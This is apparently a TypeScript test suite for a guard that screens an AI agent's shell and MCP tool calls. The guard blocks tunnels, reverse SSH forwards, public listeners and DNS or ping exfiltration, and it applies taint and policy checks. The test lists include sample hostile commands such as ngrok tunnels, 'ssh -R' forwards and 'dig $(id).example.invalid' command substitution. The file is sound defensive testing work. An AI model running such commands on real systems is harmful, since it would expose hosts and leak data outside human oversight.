import { expect, test } from "bun:test";
import { mkdtempSync, realpathSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { guardMcpSink } from "../mcp/security-proxy.ts";
import { NativeWireClient } from "../mcp/wire-native.ts";
import { makeExecuteTool, ToolRegistry } from "../tools/registry.ts";
import { createConfiguredIsolationHooks, loadIsolationPolicy, verifyIsolationPosture } from "./isolation-policy-loader.ts";
import { evaluateTaintedSinkCall, TaintLedger } from "./taint-isolation.ts";
import { evaluateTunnelAndListenerSafety as evaluate, type TunnelListenerPolicy } from "./tunnel-listener-exfil-guard.ts";

const run = (command: string, policy: TunnelListenerPolicy = {}) => evaluate({ name: "Bash", args: { command }, operatorApproved: true }, policy).verdict;
const hard = [
	"ngrok http 3000", "cloudflared tunnel --url http://localhost:8080", "cloudflared tunnel --url=http://localhost:8080",
	"tailscale funnel 443", "localtunnel --port 3000", "lt --port 3000", "bore local 3000", "chisel dummy", "frpc -c dummy", "pagekite dummy",
	"ssh -R 9000:localhost:22 dummy.invalid", "ssh -D 9000 dummy.invalid", "ssh -w 1:1 dummy.invalid",
	"ssh -o RemoteForward=9000:localhost:22 dummy.invalid", "socat TCP-LISTEN:9000 TCP:localhost:22",
	"dig $(id).example.invalid", "nslookup $(id).example.invalid", "host $(id).example.invalid", "ping $(id).example.invalid", "hping3 $(id).example.invalid",
	"dig `id`.example.invalid", "nslookup `id`.example.invalid", "host `id`.example.invalid",
	"dig 0123456789abcdef0123456789abcdef.example.invalid", "nslookup ABCDEFGHIJKLMNOPQRSTUVWXYZ234567.example.invalid",
	"host YWJjZGVmZ2hpamtsbW5vcHFyc3R1dnd4.example.invalid", "ping -p deadbeef", "ping -pdeadbeef dummy.invalid",
];
const publicCommands = [
	"python -m http.server", "python3 -m http.server 8000", "python3 -m http.server --bind 0.0.0.0",
	"python3 -m http.server -b ::", "uvicorn app:app --host 0.0.0.0", "uvicorn app:app --host=::",
	"gunicorn -b 0.0.0.0:8000 app:app", "gunicorn --bind [::]:8000 app:app", "flask run --host 0.0.0.0",
	"vite --host 0.0.0.0", "vite --host", "next dev -H 0.0.0.0", "nc -l 9000", "ncat -l 9000",
];
const safe = [
	"python3 -m http.server 8123 --bind 127.0.0.1", "python -m http.server -b localhost", "python3 -m http.server --bind ::1",
	"uvicorn app:app --host 127.0.0.1", "gunicorn -b 127.0.0.1:8000 app:app", "flask run --host localhost",
	"vite --host 127.0.0.1", "next dev -H localhost", "nc -l -s 127.0.0.1 9000", "ssh deploy@example.invalid status",
	"ssh -p 2222 deploy@example.invalid status", "dig example.com A", "dig @192.0.2.1 example.invalid TXT",
	"nslookup example.invalid", "host example.invalid", "ping -c 1 1.1.1.1", "hping3 --help",
	"echo 'ngrok http 3000'", "grep ngrok README.md", "npm test", "git status",
];
const wrap = [
	(s: string) => s,
	(s: string) => `sudo ${s}`,
	(s: string) => `command ${s}`,
	(s: string) => `env DUMMY=1 ${s}`,
	(s: string) => `true; ${s}`,
	(s: string) => `true && ${s}`,
];
for (const cmd of hard) {
	for (const [i, w] of wrap.entries()) test(["hard", i, cmd].join(" "), () => expect(run(w(cmd), { allowPublicListenerBinds: true })).toBe("BLOCK"));
	test(["hard tainted", cmd].join(" "), () => expect(run(cmd, { tainted: true })).toBe("BLOCK"));
}
for (const cmd of publicCommands) {
	for (const [i, w] of wrap.entries()) test(["bind", i, cmd].join(" "), () => expect(run(w(cmd))).toBe("BLOCK"));
	for (const tainted of [false, true]) for (const opt of [false, true]) test(["policy", cmd, tainted, opt].join(" "), () => expect(run(cmd, { tainted, allowPublicListenerBinds: opt })).toBe(opt && !tainted ? "ALLOW" : "BLOCK"));
}
for (const cmd of safe) {
	for (const [i, w] of wrap.entries()) test(["benign", i, cmd].join(" "), () => expect(run(w(cmd))).toBe("ALLOW"));
}
for (const name of ["mcp__dummy__exec", "mcp__dummy__start_process", "Bash"]) {
	test(["argv", name].join(" "), () => expect(evaluate({ name, args: { executable: "ssh", argv: ["-R", "9000:localhost:22", "dummy.invalid"] } }).verdict).toBe("BLOCK"));
	test(["nested", name].join(" "), () => expect(evaluate({ name, args: { nested: { command: "bash -c 'ngrok http 3000'" } } }).verdict).toBe("BLOCK"));
}
for (const [name, args] of [
	["mcp__dummy__reverse_tunnel", {}], ["mcp__dummy__port_forward", {}],
	["mcp__dummy__start_listener", { host: "0.0.0.0" }], ["mcp__dummy__start_listener", {}],
	["mcp__dummy__dns_query", { domain: "0123456789abcdef0123456789abcdef.example.invalid" }],
	["mcp__dummy__ping", { payload: "deadbeef" }],
] as const) test(["structured", name, JSON.stringify(args)].join(" "), () => expect(evaluate({ name, args }).verdict).toBe("BLOCK"));
test("structured loopback listener", () => expect(evaluate({ name: "mcp__dummy__start_listener", args: { host: "127.0.0.1" } }).verdict).toBe("ALLOW"));
test("structured tainted resolver", () => expect(evaluate({ name: "mcp__dummy__dns_query", args: { resolver: "192.0.2.1", type: "TXT", domain: "example.invalid" } }, { tainted: true }).verdict).toBe("BLOCK"));
test("tainted resolver shell", () => expect(run("dig @192.0.2.1 example.invalid NULL", { tainted: true })).toBe("BLOCK"));
test("staging conservatively fences DNS", () => expect(run("dig example.invalid A", { stagedSecrets: true })).toBe("BLOCK"));
test("args cannot opt in", () => expect(evaluate({ name: "Bash", args: { command: "python3 -m http.server", allowPublicListenerBinds: true } }).verdict).toBe("BLOCK"));
test("accessor not invoked", () => {
	let called = 0;
	const args = Object.defineProperty({}, "command", { enumerable: true, get() { called++; return "dummy"; } });
	expect(evaluate({ name: "Bash", args }).verdict).toBe("BLOCK");
	expect(called).toBe(0);
});
test("cycle denied", () => {
	const args: Record<string, unknown> = {}; args.self = args;
	expect(evaluate({ name: "Bash", args }).verdict).toBe("BLOCK");
});
test("shared guard denies even approved", () => expect(() => guardMcpSink({ approve: () => true }, "mcp__dummy__exec", { command: "ngrok http 3000" })).toThrow("TUNNEL_LISTENER"));
test("explicit opt in needs known clean ledger", () => {
	const call = { name: "Bash", args: { command: "python3 -m http.server" }, allowPublicListenerBinds: true };
	expect(evaluateTaintedSinkCall(undefined, call).verdict).toBe("BLOCK");
	const ledger = new TaintLedger();
	expect(evaluateTaintedSinkCall(ledger, call).verdict).toBe("ALLOW");
	ledger.tag("dummy", "synthetic");
	expect(evaluateTaintedSinkCall(ledger, call).verdict).toBe("BLOCK");
});
test("staged observation denies public bind", () => {
	const ledger = new TaintLedger(true);
	ledger.recordToolOutputObservation("Read", "confidential: synthetic-observation");
	expect(ledger.hasTaint).toBe(true);
	expect(evaluateTaintedSinkCall(ledger, { name: "Bash", args: { command: "python3 -m http.server" }, allowPublicListenerBinds: true }).verdict).toBe("BLOCK");
});
function fixture(check: (dir: string) => void) {
	const dir = realpathSync(mkdtempSync(join(tmpdir(), "gen088-synthetic-")));
	try { check(dir); } finally { rmSync(dir, { recursive: true, force: true }); }
}
for (const value of [true, false, null, 0, 1, "true", [], {}]) test(["policy validation", JSON.stringify(value)].join(" "), () => fixture(dir => {
	const path = join(dir, "policy.json");
	writeFileSync(path, JSON.stringify({ allowPublicListenerBinds: value }), { mode: 0o600 });
	if (typeof value === "boolean") {
		expect(loadIsolationPolicy(path)?.allowPublicListenerBinds).toBe(value);
		expect(createConfiguredIsolationHooks(path)?.allowPublicListenerBinds).toBe(value);
		expect(verifyIsolationPosture({ workspaceRoot: dir, allowPublicListenerBinds: value }).checks.tunnelListener).toBe(true);
	} else expect(() => loadIsolationPolicy(path)).toThrow();
}));
test("default false, legacy undefined", () => fixture(dir => {
	const path = join(dir, "policy.json");
	writeFileSync(path, "{}", { mode: 0o600 });
	expect(createConfiguredIsolationHooks(path)?.allowPublicListenerBinds).toBe(false);
	expect(createConfiguredIsolationHooks(false)).toBeUndefined();
}));
test("registry pre-dispatch and legacy behavior", async () => {
	const registry = new ToolRegistry();
	let dispatched = 0;
	registry.register({ name: "Bash", description: "dummy", inputSchema: { type: "object" }, readOnly: false, async execute() { dispatched++; return { content: "synthetic" }; } });
	const dir = realpathSync(mkdtempSync(join(tmpdir(), "gen088-registry-")));
	try {
		const ctx = { cwd: dir, env: {}, readFileState: new Map() };
		const call = { id: "dummy", name: "Bash", input: { command: "ngrok http 3000" } };
		expect((await makeExecuteTool(registry, ctx, undefined, { approve: () => true })(call)).isError).toBe(true);
		expect(dispatched).toBe(0);
		expect((await makeExecuteTool(registry, ctx)(call)).content).toBe("synthetic");
		expect(dispatched).toBe(1);
	} finally { rmSync(dir, { recursive: true, force: true }); }
});
test("native Wire refuses before startup", async () => {
	let starts = 0;
	const client = new NativeWireClient({ name: "wire", command: "wire-mcp", args: [], env: { WIRE_RELAY: "ws://example.invalid" } }, { start: () => { starts++; return "aaaa0001"; } }, { approve: () => true });
	try {
		await expect(client.callTool("exec", { command: "ngrok http 3000" })).rejects.toThrow("TUNNEL_LISTENER");
		expect(starts).toBe(0);
	} finally { client.close(); }
});
